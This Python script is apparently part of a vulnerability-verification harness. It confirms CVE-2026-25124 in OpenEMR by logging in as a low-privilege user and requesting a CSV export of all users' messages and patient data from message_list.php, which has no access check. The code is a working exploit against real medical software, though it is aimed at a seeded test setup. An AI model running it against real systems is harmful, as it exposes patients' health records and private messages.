#!/usr/bin/env python3
"""
CVE-2026-25124 - OpenEMR < 8.0.0 message_list.php report export missing ACL (read/confirm only)

interface/reports/message_list.php runs its message-list queries (all users' messages +
patient data) with no permission check; only a CSRF token gates it. A low-privilege user
can export the full message list (form_csvexport=true), disclosing other users' messages
and patient identifiers.

Tested as the LOW-PRIV user. Confirm (read-only): the CSV export returns the Stage-0 seeded
admin message 'AMNDRLEAKx7' and seeded patient 'AMNDR-1001' with no authorization denial.

Canonical AMENDER interface: --target --user --password --site --probe-file
Exit: 0 confirmed, 2 not confirmed, 3 env/connection error.
"""
import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    from _amender_lib import session_login, get_csrf
    import requests
except ImportError:
    sys.exit(3)

ENDPOINT = "/interface/reports/message_list.php"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    args, _ = ap.parse_known_args()

    base = args.target.rstrip("/")
    sess = session_login(base, args.site, args.user, args.password)
    if sess is None:
        print("[-] Login failed - check credentials/site.")
        return 2
    tok = get_csrf(sess, base, args.site)
    if not tok:
        print("[-] Could not obtain CSRF token.")
        return 2
    try:
        r = sess.post(base + ENDPOINT, params={"site": args.site},
                      data={"csrf_token_form": tok, "form_refresh": "true",
                            "form_csvexport": "true", "form_from_date": "2000-01-01",
                            "form_to_date": "2100-12-31"}, timeout=20, verify=False)
        body = r.text
    except requests.RequestException as e:
        print("[-] Connection error: %s" % e)
        return 3

    if "not authori" in body.lower() or "access denied" in body.lower() or "csrfNotVerified" in body:
        print("[-] Access denied - not confirmed.")
        return 2
    disclosed = ("AMNDRLEAKx7" in body) or ("AMNDR-1001" in body)
    is_csv = ('"Date","User"' in body) or ("Type" in body and "Status" in body and "," in body)
    if disclosed and is_csv:
        print("[+] CVE-2026-25124 CONFIRMED - low-priv exported full message list (no ACL).")
        print("[+] Disclosed cross-user/patient data in CSV export:")
        for line in body.splitlines()[:5]:
            print("    " + line)
        return 0
    print("[-] Not confirmed. head=%r" % body[:160])
    return 2


if __name__ == "__main__":
    sys.exit(main())
